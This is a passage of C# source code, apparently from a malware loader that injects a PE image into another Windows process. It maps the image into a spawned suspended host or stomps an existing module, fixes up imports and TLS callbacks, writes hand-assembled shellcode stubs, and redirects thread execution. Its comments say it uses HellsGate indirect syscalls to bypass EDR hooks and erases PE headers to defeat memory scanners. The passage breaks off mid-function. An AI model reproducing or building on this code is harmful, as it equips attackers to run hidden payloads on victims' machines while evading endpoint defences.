        // Delay imports resolved eagerly — avoids __delayLoadHelper2 dependency in target CRT.
        private static void ResolveDelayIat(IntPtr hProcess, byte[] peBytes, IntPtr imageBase,
            uint delayRva, Func<uint, uint> rvaToOff)
        {
            if (delayRva == 0) return;
            uint didtOff = rvaToOff(delayRva);
            fixed (byte* rb = peBytes)
            {
                while (didtOff + 0x20 <= (uint)peBytes.Length)
                {
                    uint nameRva = *(uint*)(rb + didtOff + 0x04);
                    uint iatRva  = *(uint*)(rb + didtOff + 0x0C);
                    uint iltRva  = *(uint*)(rb + didtOff + 0x10);
                    if (nameRva == 0) break;

                    string dllName = ReadAsciiAtFileOff(peBytes, rvaToOff(nameRva));
                    if (dllName != null)
                    {
                        IntPtr hDll = LocalLoadLibrary(dllName);
                        if (hDll != IntPtr.Zero)
                            ResolveThunkArray(hProcess, peBytes, imageBase, hDll,
                                rvaToOff(iltRva != 0 ? iltRva : iatRva), iatRva, rvaToOff);
                    }
                    didtOff += 0x20;
                }
            }
        }

        // ExitProcess address — resolved once, used to redirect IAT entries to ExitThread
        // so that closing the injected PE doesn't kill the host process.
        private static IntPtr _exitThreadAddr;

        private static IntPtr GetExitThreadAddr()
        {
            if (_exitThreadAddr != IntPtr.Zero) return _exitThreadAddr;
            IntPtr k32 = NativeHelper.GetModule("kernel32.dll");
            _exitThreadAddr = NativeHelper.GetProc(k32, "ExitThread");
            return _exitThreadAddr;
        }

        private static void ResolveThunkArray(IntPtr hProcess, byte[] peBytes, IntPtr imageBase,
            IntPtr hDll, uint thunkOff, uint iatSlotRva, Func<uint, uint> rvaToOff)
        {
            IntPtr k32 = NativeHelper.GetModule("kernel32.dll");
            IntPtr exitProcessAddr = NativeHelper.GetProc(k32, "ExitProcess");
            IntPtr exitThreadAddr  = GetExitThreadAddr();

            fixed (byte* rb = peBytes)
            {
                while (thunkOff + 8 <= (uint)peBytes.Length)
                {
                    ulong thunk = *(ulong*)(rb + thunkOff);
                    if (thunk == 0) break;

                    IntPtr funcAddr;
                    if ((thunk & 0x8000000000000000UL) != 0)
                        funcAddr = LocalGetProcAddress(hDll, null, (ushort)(thunk & 0xFFFF));
                    else
                    {
                        uint nameOff = rvaToOff((uint)(thunk & 0xFFFFFFFF)) + 2;
                        string fn = ReadAsciiAtFileOff(peBytes, nameOff);
                        funcAddr = fn != null ? LocalGetProcAddress(hDll, fn, 0) : IntPtr.Zero;
                    }

                    // Redirect ExitProcess → ExitThread so closing the injected PE
                    // doesn't terminate the host process.
                    if (funcAddr == exitProcessAddr && exitThreadAddr != IntPtr.Zero)
                        funcAddr = exitThreadAddr;

                    if (funcAddr != IntPtr.Zero)
                        NtWriteVm(hProcess, new IntPtr(imageBase.ToInt64() + iatSlotRva),
                            BitConverter.GetBytes(funcAddr.ToInt64()), 8);

                    thunkOff    += 8;
                    iatSlotRva  += 8;
                }
            }
        }

        private static void SeedSecurityCookie(IntPtr hProcess, byte[] peBytes, IntPtr imageBase,
            uint loadCfgRva, long delta, Func<uint, uint> rvaToOff)
        {
            if (loadCfgRva == 0) return;
            uint lcfgOff = rvaToOff(loadCfgRva);
            if (lcfgOff + 0x60 > (uint)peBytes.Length) return;
            fixed (byte* rb = peBytes)
            {
                if (*(uint*)(rb + lcfgOff) < 0x60) return;
                ulong cookieVa = *(ulong*)(rb + lcfgOff + 0x58);
                if (cookieVa == 0) return;
                if (delta != 0) cookieVa = (ulong)((long)cookieVa + delta);
                NtWriteVm(hProcess, new IntPtr((long)cookieVa),
                    BitConverter.GetBytes(0x00002B992DDFA232UL), 8);
            }
        }

        private static void RunTlsCallbacks(IntPtr hProcess, byte[] peBytes, IntPtr imageBase,
            uint tlsRva, long delta, Func<uint, uint> rvaToOff)
        {
            if (tlsRva == 0) return;
            uint tlsFileOff = rvaToOff(tlsRva);
            if (tlsFileOff + 0x20 > (uint)peBytes.Length) return;
            fixed (byte* rb = peBytes)
            {
                ulong aoiVa = *(ulong*)(rb + tlsFileOff + 0x10);
                ulong cbVa  = *(ulong*)(rb + tlsFileOff + 0x18);
                if (delta != 0)
                {
                    if (aoiVa != 0) aoiVa = (ulong)((long)aoiVa + delta);
                    if (cbVa  != 0) cbVa  = (ulong)((long)cbVa  + delta);
                }
                if (aoiVa != 0)
                    NtWriteVm(hProcess, new IntPtr((long)aoiVa), new byte[4], 4);
                if (cbVa == 0) return;
                for (int ci = 0; ci < 64; ci++)
                {
                    byte[] cbBuf = new byte[8];
                    if (!NtReadVm(hProcess, new IntPtr((long)cbVa + ci * 8), cbBuf, 8)) break;
                    long cbAddr = BitConverter.ToInt64(cbBuf, 0);
                    if (cbAddr == 0) break;
                    byte[] stub = BuildCall3Stub(new IntPtr(cbAddr),
                        (ulong)imageBase.ToInt64(), 1, 0, IntPtr.Zero);
                    IntPtr tlsMem = NtAllocVm(hProcess, IntPtr.Zero, (uint)stub.Length, 0x40);
                    if (tlsMem == IntPtr.Zero) break;
                    NtWriteVm(hProcess, tlsMem, stub, stub.Length);
                    RemoteCall(hProcess, tlsMem, IntPtr.Zero);
                    NtFreeVm(hProcess, tlsMem);
                }
            }
        }

        // Allocate bootstrap stub in target process:
        //   1. RtlAddFunctionTable(pdata, count, imageBase)  — register exception handlers
        //   2. call realEp                                    — run injected PE entry point
        //   3. ExitThread(rax)                               — when EP returns, kill only
        //                                                       this thread, not the host process
        // If excRva==0 the RtlAddFunctionTable step is skipped (step 1 omitted).
        private static IntPtr BuildBootstrap(IntPtr hProcess, IntPtr imageBase,
            uint excRva, uint excSize, IntPtr realEp)
        {
            IntPtr k32        = NativeHelper.GetModule("kernel32.dll");
            IntPtr pExitThread = NativeHelper.GetProc(k32, "ExitThread");

            // Need ExitThread to avoid killing host on EP return; fall back to plain jmp if missing
            bool safeExit = pExitThread != IntPtr.Zero;

            IntPtr pRtlAdd = IntPtr.Zero;
            bool doRtl = excRva != 0 && excSize != 0;
            if (doRtl)
            {
                pRtlAdd = NativeHelper.GetProc(NativeHelper.GetModule("ntdll.dll"), "RtlAddFunctionTable");
                if (pRtlAdd == IntPtr.Zero) doRtl = false;
            }

            // Stub layout (worst case ~120 bytes):
            //   sub  rsp, 0x28
            //   [if doRtl]
            //     mov rcx, pdataAddr
            //     mov rdx, entryCount
            //     mov r8,  imageBase
            //     mov rax, RtlAddFunctionTable
            //     call rax
            //   add  rsp, 0x28
            //   sub  rsp, 0x28          ; fresh shadow for EP call
            //   mov  rax, realEp
            //   call rax
            //   [if safeExit]
            //     mov  rcx, rax         ; pass EP return value as exit code
            //     mov  rax, ExitThread
            //     add  rsp, 0x28
            //     jmp  rax
            //   [else]
            //     add  rsp, 0x28
            //     ret
            byte[] bs = new byte[128];
            int bo = 0;
            void BE(byte b)   { bs[bo++] = b; }
            void BE8(ulong v) { for (int k = 0; k < 8; k++) bs[bo++] = (byte)(v >> (k * 8)); }

            BE(0x48); BE(0x83); BE(0xEC); BE(0x28);   // sub rsp, 0x28

            if (doRtl)
            {
                ulong pdataAddr  = (ulong)(imageBase.ToInt64() + excRva);
                ulong entryCount = excSize / 12u;
                BE(0x48); BE(0xB9); BE8(pdataAddr);                      // mov rcx, pdata
                BE(0x48); BE(0xBA); BE8(entryCount);                     // mov rdx, count
                BE(0x49); BE(0xB8); BE8((ulong)imageBase.ToInt64());     // mov r8,  imageBase
                BE(0x48); BE(0xB8); BE8((ulong)pRtlAdd.ToInt64());      // mov rax, RtlAddFunctionTable
                BE(0xFF); BE(0xD0);                                       // call rax
            }

            BE(0x48); BE(0x83); BE(0xC4); BE(0x28);   // add rsp, 0x28
            BE(0x48); BE(0x83); BE(0xEC); BE(0x28);   // sub rsp, 0x28  (fresh frame for EP)
            BE(0x48); BE(0xB8); BE8((ulong)realEp.ToInt64());            // mov rax, realEp
            BE(0xFF); BE(0xD0);                                           // call rax

            if (safeExit)
            {
                BE(0x48); BE(0x89); BE(0xC1);                            // mov rcx, rax
                BE(0x48); BE(0xB8); BE8((ulong)pExitThread.ToInt64());  // mov rax, ExitThread
                BE(0x48); BE(0x83); BE(0xC4); BE(0x28);                 // add rsp, 0x28
                BE(0xFF); BE(0xE0);                                       // jmp rax
            }
            else
            {
                BE(0x48); BE(0x83); BE(0xC4); BE(0x28);                 // add rsp, 0x28
                BE(0xC3);                                                  // ret
            }

            IntPtr bsMem = NtAllocVm(hProcess, IntPtr.Zero, (uint)bo, 0x04);
            if (bsMem == IntPtr.Zero) return realEp;
            NtWriteVm(hProcess, bsMem, bs, bo);
            NtProtVm(hProcess, bsMem, (IntPtr)bo, 0x20 /* RX */, out _);
            return bsMem;
        }

        // Erase PE signatures — the two magic values memory scanners key on.
        // Zeroing the full header breaks PE runtimes that read their own headers (SxS, LDR).
        // Erasing only MZ (offset 0, 2 bytes) and PE\0\0 (at e_lfanew, 4 bytes) removes
        // the scanner heuristic without touching fields the loader depends on.
        private static void WipeHeaders(IntPtr hProcess, IntPtr imageBase, uint lfanew)
        {
            IntPtr sz = (IntPtr)Math.Max(lfanew + 4u, 4u);
            NtProtVm(hProcess, imageBase, sz, 0x04 /* RW */, out uint oldProt);
            NtWriteVm(hProcess, imageBase, new byte[2], 2);
            if (lfanew >= 2)
                NtWriteVm(hProcess, new IntPtr(imageBase.ToInt64() + lfanew), new byte[4], 4);
            NtProtVm(hProcess, imageBase, sz, oldProt, out _);
        }

        // ── HellsGate indirect-syscall wrappers ───────────────────────────────
        // All cross-process memory operations go through these instead of the
        // k32/ntdll delegates so that EDR userland hooks on the Nt* stubs are bypassed.

        private static bool NtWriteVm(IntPtr hProcess, IntPtr addr, byte[] buf, int len)
        {
            fixed (byte* p = buf)
            {
                uint st = HellsGate.Invoke("NtWriteVirtualMemory",
                    (ulong)hProcess.ToInt64(),
                    (ulong)addr.ToInt64(),
                    (ulong)p,
                    (ulong)len,
                    0);
                return st == 0;
            }
        }

        private static bool NtReadVm(IntPtr hProcess, IntPtr addr, byte[] buf, int len)
        {
            fixed (byte* p = buf)
            {
                uint st = HellsGate.Invoke("NtReadVirtualMemory",
                    (ulong)hProcess.ToInt64(),
                    (ulong)addr.ToInt64(),
                    (ulong)p,
                    (ulong)len,
                    0);
                return st == 0;
            }
        }

        // MEM_COMMIT|MEM_RESERVE = 0x3000; falls back to IntPtr.Zero base on failure.
        private static IntPtr NtAllocVm(IntPtr hProcess, IntPtr hint, uint size, uint prot)
        {
            IntPtr addr = hint;
            ulong  sz   = size;
            fixed (byte* dummy = new byte[1])
            {
                uint st = HellsGate.Invoke("NtAllocateVirtualMemory",
                    (ulong)hProcess.ToInt64(),
                    (ulong)(&addr),
                    0,
                    (ulong)(&sz),
                    0x3000,
                    prot);
                if (st != 0 && hint != IntPtr.Zero)
                {
                    addr = IntPtr.Zero;
                    sz   = size;
                    st   = HellsGate.Invoke("NtAllocateVirtualMemory",
                        (ulong)hProcess.ToInt64(),
                        (ulong)(&addr),
                        0,
                        (ulong)(&sz),
                        0x3000,
                        prot);
                }
                return st == 0 ? addr : IntPtr.Zero;
            }
        }

        private static bool NtProtVm(IntPtr hProcess, IntPtr addr, IntPtr size, uint prot, out uint old)
        {
            uint o = 0;
            uint st = HellsGate.Invoke("NtProtectVirtualMemory",
                (ulong)hProcess.ToInt64(),
                (ulong)(&addr),
                (ulong)(&size),
                prot,
                (ulong)(&o));
            old = o;
            return st == 0;
        }

        // MEM_RELEASE = 0x8000; size must be 0 for MEM_RELEASE.
        private static void NtFreeVm(IntPtr hProcess, IntPtr addr)
        {
            ulong sz = 0;
            HellsGate.Invoke("NtFreeVirtualMemory",
                (ulong)hProcess.ToInt64(),
                (ulong)(&addr),
                (ulong)(&sz),
                0x8000);
        }


        // ── module stomping ───────────────────────────────────────────────────
        // Walk hProcess VAS, collect all suitable MEM_IMAGE candidates (size >= minSize,
        // not blacklisted), then pick the one whose base is closest to prefBase so that
        // the relocation delta is minimised (ideally zero).
        // Blacklist: ntdll, kernel32, kernelbase, clr/coreclr/mscorwks, combase, user32, win32u
        private static IntPtr FindStompTarget(IntPtr hProcess, uint minSize, ulong prefBase = 0)
        {
            string[] blacklist = {
                "ntdll.dll", "kernel32.dll", "kernelbase.dll",
                "clr.dll", "coreclr.dll", "mscorwks.dll",
                "combase.dll", "user32.dll", "win32u.dll"
            };

            const uint MEM_IMAGE  = 0x1000000;
            const uint MEM_COMMIT = 0x1000;
            const int  MBI_SIZE   = 48;

            // Best candidate so far
            ulong bestBase      = 0;
            ulong bestFootprint = 0;
            ulong bestDist      = ulong.MaxValue;

            ulong addr = 0x10000;
            while (addr < 0x7FFFFFFF0000UL)
            {
                var mbi = new MEMORY_BASIC_INFORMATION64();
                if (_ntQueryVm(hProcess, new IntPtr((long)addr), 0,
                        ref mbi, (UIntPtr)MBI_SIZE, out _) != 0) break;
                if (mbi.RegionSize == 0) break;

                if ((mbi.State & MEM_COMMIT) != 0 &&
                    (mbi.Type  & MEM_IMAGE)  != 0 &&
                    mbi.BaseAddress == mbi.AllocationBase)
                {
                    ulong modBase   = mbi.AllocationBase;
                    ulong footprint = 0;
                    ulong scan      = modBase;

                    while (scan < 0x7FFFFFFF0000UL)
                    {
                        var r = new MEMORY_BASIC_INFORMATION64();
                        if (_ntQueryVm(hProcess, new IntPtr((long)scan), 0,
                                ref r, (UIntPtr)MBI_SIZE, out _) != 0) break;
                        if (r.RegionSize == 0) break;
                        if (r.AllocationBase != modBase || (r.Type & MEM_IMAGE) == 0) break;
                        footprint += r.RegionSize;
                        scan      += r.RegionSize;
                    }

                    if (footprint >= minSize)
                    {
                        byte[] magic = new byte[2];
                        if (NtReadVm(hProcess, new IntPtr((long)modBase), magic, 2) &&
                            magic[0] == 0x4D && magic[1] == 0x5A)
                        {
                            bool ok = false, bad = false;
                            IntPtr hFnBuf = Marshal.AllocHGlobal(1024);
                            try
                            {
                                uint qst = _ntQueryVmRaw(hProcess, new IntPtr((long)modBase), 2,
                                    hFnBuf, (UIntPtr)1024, out UIntPtr retLen);
                                if (qst == 0 && retLen.ToUInt64() > 16)
                                {
                                    ushort wByteLen = (ushort)Marshal.ReadInt16(hFnBuf, 0);
                                    int charLen = Math.Min((int)wByteLen, 1024 - 16) / 2;
                                    if (charLen > 0)
                                    {
                                        byte[] fnBuf = new byte[1024];
                                        Marshal.Copy(hFnBuf, fnBuf, 0, 1024);
                                        string lower = System.Text.Encoding.Unicode
                                            .GetString(fnBuf, 16, charLen * 2)
                                            .ToLowerInvariant();
                                        ok = true;
                                        foreach (string bl in blacklist)
                                            if (lower.EndsWith(bl)) { bad = true; break; }
                                    }
                                }
                            }
                            finally { Marshal.FreeHGlobal(hFnBuf); }

                            if (ok && !bad)
                            {
                                // Prefer candidate closest to prefBase to minimise reloc delta
                                ulong dist = prefBase == 0 ? 0
                                    : modBase > prefBase ? modBase - prefBase
                                    : prefBase - modBase;
                                if (dist < bestDist)
                                {
                                    bestBase      = modBase;
                                    bestFootprint = footprint;
                                    bestDist      = dist;
                                }
                            }
                        }
                    }

                    addr = scan;
                    continue;
                }

                addr = mbi.BaseAddress + mbi.RegionSize;
            }

            if (bestBase == 0) return IntPtr.Zero;

#if DEBUG
            Console.WriteLine($"[DBG] StompTarget=0x{bestBase:X} footprint=0x{bestFootprint:X} dist=0x{bestDist:X} prefBase=0x{prefBase:X}");
#endif
            NtProtVm(hProcess, new IntPtr((long)bestBase),
                new IntPtr((long)bestFootprint), 0x04 /* PAGE_READWRITE */, out _);
            return new IntPtr((long)bestBase);
        }

        // ── helpers ───────────────────────────────────────────────────────────

        private static bool SpawnSuspended(string cmd, out PROCESS_INFORMATION pi)
        {
            var si = new STARTUPINFO { cb = (uint)Marshal.SizeOf<STARTUPINFO>() };
            return _createProcess(null, cmd, IntPtr.Zero, IntPtr.Zero, false,
                0x04 /* CREATE_SUSPENDED */, IntPtr.Zero, null, ref si, out pi);
        }

        // Returns host EP and pebImageBaseField (address of PEB+0x10 in target process,
        // the ImageBaseAddress field) so caller can patch it after mapping a new image.
        private static bool GetHostEP(IntPtr hProcess, out IntPtr ep, out IntPtr pebImageBaseField)
        {
            ep = IntPtr.Zero;
            pebImageBaseField = IntPtr.Zero;
            var  pbi    = new PROCESS_BASIC_INFORMATION();
            uint retLen = 0;
            if (_zwQueryInfo(hProcess, 0, ref pbi, (uint)(IntPtr.Size * 6), ref retLen) != 0)
                return false;
            if (pbi.PebBaseAddress == IntPtr.Zero) return false;

            pebImageBaseField = new IntPtr(pbi.PebBaseAddress.ToInt64() + 0x10);

            byte[] addrBuf = new byte[IntPtr.Size];
            if (!NtReadVm(hProcess, pebImageBaseField, addrBuf, addrBuf.Length)) return false;
            IntPtr imageBase = new IntPtr(BitConverter.ToInt64(addrBuf, 0));

            byte[] hdr = new byte[0x200];
            if (!NtReadVm(hProcess, imageBase, hdr, hdr.Length)) return false;

            uint lfanew = BitConverter.ToUInt32(hdr, 0x3C);
            uint epRva  = BitConverter.ToUInt32(hdr, (int)(lfanew + 0x28));
            ep = new IntPtr(imageBase.ToInt64() + epRva);
            return ep != IntPtr.Zero;
        }

        // Set RIP of a suspended thread via NtGetContextThread / NtSetContextThread.
        // x64 CONTEXT is 0x4D0 bytes, must be 16-byte aligned.
        // CONTEXT_FLAGS offset = 0x30, RIP offset = 0xF8.
        // We allocate an over-sized byte[] and align the pointer manually.
        private static bool SetThreadRip(IntPtr hThread, IntPtr rip)
        {
            const int CONTEXT_SIZE  = 0x4D0;
            const int CONTEXT_ALIGN = 16;
            const int FLAGS_OFFSET  = 0x30;
            const int RIP_OFFSET    = 0xF8;
            const uint CONTEXT_FULL = 0x10000B;

            // AllocHGlobal returns memory from the process heap which is always
            // at least 8-byte aligned; we over-allocate by (ALIGN-1) and round up
            // to guarantee 16-byte alignment required by NtGetContextThread.
            IntPtr raw = Marshal.AllocHGlobal(CONTEXT_SIZE + CONTEXT_ALIGN - 1);
            try
            {
                long aligned = (raw.ToInt64() + CONTEXT_ALIGN - 1) & ~(long)(CONTEXT_ALIGN - 1);
                IntPtr pCtx = new IntPtr(aligned);

                // Zero the context buffer then set ContextFlags
                for (int i = 0; i < CONTEXT_SIZE; i++)
                    Marshal.WriteByte(pCtx, i, 0);
                Marshal.WriteInt32(pCtx, FLAGS_OFFSET, (int)CONTEXT_FULL);

                if (_ntGetContext(hThread, pCtx) != 0) return false;
                Marshal.WriteInt64(pCtx, RIP_OFFSET, rip.ToInt64());
                return _ntSetContext(hThread, pCtx) == 0;
            }
            finally
            {
                Marshal.FreeHGlobal(raw);
            }
        }

        // FF 25 00000000 <8-byte abs addr> — 14-byte absolute JMP
        private static void WriteTrampoline(IntPtr hProcess, IntPtr at, IntPtr dest)
        {
            byte[] tramp = new byte[14];
            tramp[0] = 0xFF; tramp[1] = 0x25;
            long addr = dest.ToInt64();
            for (int i = 0; i < 8; i++)
                tramp[6 + i] = (byte)(addr >> (i * 8));

            NtProtVm(hProcess, at, (IntPtr)tramp.Length, 0x40 /* RWX */, out uint old);
            NtWriteVm(hProcess, at, tramp, tramp.Length);
            NtProtVm(hProcess, at, (IntPtr)tramp.Length, old, out _);
        }

        // Execute func(param) in target process via NtCreateThreadEx.
        // NtCreateThreadEx takes 11 parameters — exceeds HellsGate 8-arg limit.
        // We use the resolved delegate (hooked ntdll stub is still fine here since EDR
        // hooks NtCreateThreadEx at the Win32 layer; the actual syscall is ZwCreateThreadEx).
        private static void RemoteCall(IntPtr hProcess, IntPtr func, IntPtr param)
        {
            uint st = _ntCreateThreadEx(out IntPtr hThread,
                0x1FFFFF, IntPtr.Zero, hProcess,
                func, param, 0,
                UIntPtr.Zero, UIntPtr.Zero, UIntPtr.Zero, IntPtr.Zero);
#if DEBUG
            Console.WriteLine($"[DBG] NtCreateThreadEx st=0x{st:X} hThread=0x{hThread.ToInt64():X} func=0x{func.ToInt64():X}");
#endif
            if (st != 0 || hThread == IntPtr.Zero) return;
            _waitForSingleObject(hThread, 5000);
            _closeHandle(hThread);
        }

        // Call func(rcx, rdx) in target process; write 8-byte result to outBuf, read back.
        // x64 ABI requires 32-byte shadow space + stack 16-byte aligned before call.
        // Thread entry RSP is already 16-aligned, so sub rsp,28h makes it 16-aligned at call site.
        //
        // Stub layout (52 bytes):
        //   48 83 EC 28          sub  rsp, 0x28      ; shadow space + align
        //   48 B9 <8>            mov  rcx, a1
        //   48 BA <8>            mov  rdx, a2
        //   48 B8 <8>            mov  rax, func
        //   FF D0                call rax
        //   48 A3 <8>            mov  qword [outBuf], rax
        //   48 83 C4 28          add  rsp, 0x28
        //   C3                   ret
        private static IntPtr RemoteCall64(IntPtr hProcess, IntPtr func,
            ulong a1, ulong a2, IntPtr outBuf)
        {
            byte[] stub = new byte[52];
            int o = 0;
            void E(byte b)   { stub[o++] = b; }
            void E8(ulong v) { for (int k = 0; k < 8; k++) stub[o++] = (byte)(v >> (k * 8)); }

            // sub rsp, 0x28
            E(0x48); E(0x83); E(0xEC); E(0x28);
            // mov rcx, a1
            E(0x48); E(0xB9); E8(a1);
            // mov rdx, a2
            E(0x48); E(0xBA); E8(a2);
            // mov rax, func
            E(0x48); E(0xB8); E8((ulong)func.ToInt64());
            // call rax
            E(0xFF); E(0xD0);
            // mov qword ptr [outBuf], rax
            E(0x48); E(0xA3); E8((ulong)outBuf.ToInt64());
            // add rsp, 0x28
            E(0x48); E(0x83); E(0xC4); E(0x28);
            // ret
            E(0xC3);

            IntPtr stubMem = NtAllocVm(hProcess, IntPtr.Zero, (uint)stub.Length, 0x40 /* RWX */);
            if (stubMem == IntPtr.Zero) return IntPtr.Zero;
            NtWriteVm(hProcess, stubMem, stub, stub.Length);
            RemoteCall(hProcess, stubMem, IntPtr.Zero);
            NtFreeVm(hProcess, stubMem);

            byte[] res = new byte[8];
            NtReadVm(hProcess, outBuf, res, 8);
            return new IntPtr(BitConverter.ToInt64(res, 0));
        }

        // Build a 3-arg call stub: func(a1, a2, a3), optionally writes rax to outBuf.
        // Stub layout (64 bytes):
        //   sub  rsp, 0x28
        //   mov  rcx, a1
        //   mov  rdx, a2
        //   mov  r8,  a3
        //   mov  rax, func
        //   call rax
        //   [if outBuf != 0] mov qword [outBuf], rax
        //   add  rsp, 0x28
        //   ret
        private static byte[] BuildCall3Stub(IntPtr func, ulong a1, ulong a2, ulong a3, IntPtr outBuf)
        {
            byte[] stub = new byte[64];
            int o = 0;
            void E(byte b)   { stub[o++] = b; }
            void E8(ulong v) { for (int k = 0; k < 8; k++) stub[o++] = (byte)(v >> (k * 8)); }

            E(0x48); E(0x83); E(0xEC); E(0x28);          // sub  rsp, 0x28
            E(0x48); E(0xB9); E8(a1);                     // mov  rcx, a1
            E(0x48); E(0xBA); E8(a2);                     // mov  rdx, a2
            E(0x49); E(0xB8); E8(a3);                     // mov  r8,  a3
            E(0x48); E(0xB8); E8((ulong)func.ToInt64());  // mov  rax, func
            E(0xFF); E(0xD0);                              // call rax
            if (outBuf != IntPtr.Zero)
            {
                E(0x48); E(0xA3); E8((ulong)outBuf.ToInt64()); // mov qword [outBuf], rax
            }
            E(0x48); E(0x83); E(0xC4); E(0x28);          // add  rsp, 0x28
            E(0xC3);                                       // ret
            return stub;
        }

        // ── local IAT helpers (used before target process is resumed) ────────

        [UnmanagedFunctionPointer(CallingConvention.Winapi, CharSet = CharSet.Ansi)]
        private delegate IntPtr DLoadLibraryA(string name);
        [UnmanagedFunctionPointer(CallingConvention.Winapi, CharSet = CharSet.Ansi)]
        private delegate IntPtr DGetModuleHandleA(string name);
        [UnmanagedFunctionPointer(CallingConvention.Winapi, CharSet = CharSet.Ansi)]
        private delegate IntPtr DGetProcAddress(IntPtr hMod, string procName);
        [UnmanagedFunctionPointer(CallingConvention.Winapi)]
        private delegate IntPtr DGetProcAddressOrd(IntPtr hMod, IntPtr ordinal);

        private static IntPtr LocalLoadLibrary(string name)
        {
            IntPtr k32 = NativeHelper.GetModule("kernel32.dll");
            IntPtr gmh = NativeHelper.GetProc(k32, "GetModuleHandleA");
            if (gmh != IntPtr.Zero)
            {
                var fh = Marshal.GetDelegateForFunctionPointer<DGetModuleHandleA>(gmh);
                IntPtr h = fh(name);
                if (h != IntPtr.Zero) return h;
            }
            IntPtr fn = NativeHelper.GetProc(k32, "LoadLibraryA");
            if (fn == IntPtr.Zero) return IntPtr.Zero;
            return Marshal.GetDelegateForFunctionPointer<DLoadLibraryA>(fn)(name);
        }

        private static IntPtr LocalGetProcAddress(IntPtr hMod, string name, ushort ord)
        {
            IntPtr k32 = NativeHelper.GetModule("kernel32.dll");
            IntPtr fn  = NativeHelper.GetProc(k32, "GetProcAddress");
            if (fn == IntPtr.Zero) return IntPtr.Zero;
            IntPtr result;
            if (name != null)
                result = Marshal.GetDelegateForFunctionPointer<DGetProcAddress>(fn)(hMod, name);
            else
                result = Marshal.GetDelegateForFunctionPointer<DGetProcAddressOrd>(fn)(hMod, new IntPtr(ord));
            if (result != IntPtr.Zero)
                result = ResolveForwardChain(hMod, result, 0);
            return result;
        }

        private static unsafe IntPtr ResolveForwardChain(IntPtr hMod, IntPtr addr, int depth)
        {
            if (depth > 8 || hMod == IntPtr.Zero || addr == IntPtr.Zero) return addr;
            byte* base_ = (byte*)hMod;
            uint lfanew = *(uint*)(base_ + 0x3C);
            byte* nth = base_ + lfanew;
            if (*(uint*)nth != 0x00004550) return addr;
            ushort magic = *(ushort*)(nth + 0x18);
            uint eatRva  = magic == 0x020B ? *(uint*)(nth + 0x88) : *(uint*)(nth + 0x78);
            uint eatSize = magic == 0x020B ? *(uint*)(nth + 0x8C) : *(uint*)(nth + 0x7C);
            if (eatRva == 0 || eatSize == 0) return addr;
            ulong eatStart = (ulong)hMod.ToInt64() + eatRva;
            ulong eatEnd   = eatStart + eatSize;
            ulong addrVal  = (ulong)addr.ToInt64();
            if (addrVal < eatStart || addrVal >= eatEnd) return addr;
            string fwd = Marshal.PtrToStringAnsi(addr);
            if (fwd == null) return addr;
            int dot = fwd.IndexOf('.');
            if (dot < 0) return addr;
            string fwdDll  = fwd.Substring(0, dot) + ".dll";
            string fwdFunc = fwd.Substring(dot + 1);
            IntPtr fwdMod = LocalLoadLibrary(fwdDll);
            if (fwdMod == IntPtr.Zero) return IntPtr.Zero;
            if (fwdFunc.Length > 1 && fwdFunc[0] == '#')
            {
                if (!ushort.TryParse(fwdFunc.Substring(1), out ushort fwdOrd)) return IntPtr.Zero;
                return LocalGetProcAddress(fwdMod, null, fwdOrd);
            }
            return LocalGetProcAddress(fwdMod, fwdFunc, 0);
        }

        // ── remote Ldr stubs (for post-resume use if needed) ─────────────────

        // LdrLoadDll(NULL, NULL, &UNICODE_STRING, &HMODULE) in target process.
        // Signature: NTSTATUS LdrLoadDll(PWSTR PathToFile, PULONG Flags,
        //                                PUNICODE_STRING ModuleFileName, PHANDLE ModuleHandle)
        // Memory layout of the remote block (all offsets from buf base):
        //   [0x000] UNICODE_STRING (16 bytes: Length, MaxLength, Buffer ptr)
        //   [0x010] wchar_t[260]   DLL name in UTF-16LE  (520 bytes)
        //   [0x218] HMODULE slot   8 bytes result
        //   [0x220] stub           128 bytes shellcode
        //
        // UNICODE_STRING x64: USHORT Length, USHORT MaxLength, padding 4, PWSTR Buffer (8)
        // Total block: 0x220 + 128 = 0x2A0
        private static IntPtr RemoteLdrLoadDll(IntPtr hProcess, IntPtr pLdrLoadDll, string dllName)
        {
            char[] wcs   = dllName.ToCharArray();
            ushort wlen  = (ushort)(wcs.Length * 2);
            ushort wmaxl = (ushort)(wlen + 2);

            // Allocate remote block RW, write data, build stub, flip to RX stub page
            const int USTR_OFF  = 0x000; // UNICODE_STRING (16 bytes)
            const int WNAME_OFF = 0x010; // wchar_t[260]
            const int HMOD_OFF  = 0x218; // HMODULE output (8 bytes)
            const int STUB_OFF  = 0x220; // shellcode (128 bytes)
            const int BLOCK_SZ  = 0x2A0;

            IntPtr buf = NtAllocVm(hProcess, IntPtr.Zero, BLOCK_SZ, 0x04);
            if (buf == IntPtr.Zero) return IntPtr.Zero;

            byte[] block = new byte[BLOCK_SZ];

            // UNICODE_STRING: Length, MaxLength (USHORT), 4-byte pad, Buffer (8-byte VA)
            BitConverter.GetBytes(wlen ).CopyTo(block, USTR_OFF + 0);
            BitConverter.GetBytes(wmaxl).CopyTo(block, USTR_OFF + 2);
            ulong wnameva = (ulong)(buf.ToInt64() + WNAME_OFF);
            BitConverter.GetBytes(wnameva).CopyTo(block, USTR_OFF + 8);

            // Wide DLL name
            byte[] wbytes = System.Text.Encoding.Unicode.GetBytes(dllName);
            Buffer.BlockCopy(wbytes, 0, block, WNAME_OFF, Math.Min(wbytes.Length, 518));

            NtWriteVm(hProcess, buf, block, BLOCK_SZ);

            // Stub: LdrLoadDll(NULL, NULL, &ustr, &hmod)
            ulong pustr = (ulong)(buf.ToInt64() + USTR_OFF);
            ulong phmod = (ulong)(buf.ToInt64() + HMOD_OFF);
            ulong pfn   = (ulong)pLdrLoadDll.ToInt64();

            byte[] stub = new byte[80];
            int so = 0;
            void S(byte b)   { stub[so++] = b; }
            void S8(ulong v) { for (int k = 0; k < 8; k++) stub[so++] = (byte)(v >> (k*8)); }

            S(0x48); S(0x83); S(0xEC); S(0x28);   // sub  rsp, 0x28
            S(0x48); S(0x31); S(0xC9);             // xor  rcx, rcx   (PathToFile = NULL)
            S(0x48); S(0x31); S(0xD2);             // xor  rdx, rdx   (Flags = NULL)
            S(0x49); S(0xB8); S8(pustr);           // mov  r8, &ustr
            S(0x49); S(0xB9); S8(phmod);           // mov  r9, &hmod
            S(0x48); S(0xB8); S8(pfn);             // mov  rax, LdrLoadDll
            S(0xFF); S(0xD0);                      // call rax
            S(0x48); S(0x83); S(0xC4); S(0x28);   // add  rsp, 0x28
            S(0xC3);                                // ret

            IntPtr stubPtr = new IntPtr(buf.ToInt64() + STUB_OFF);
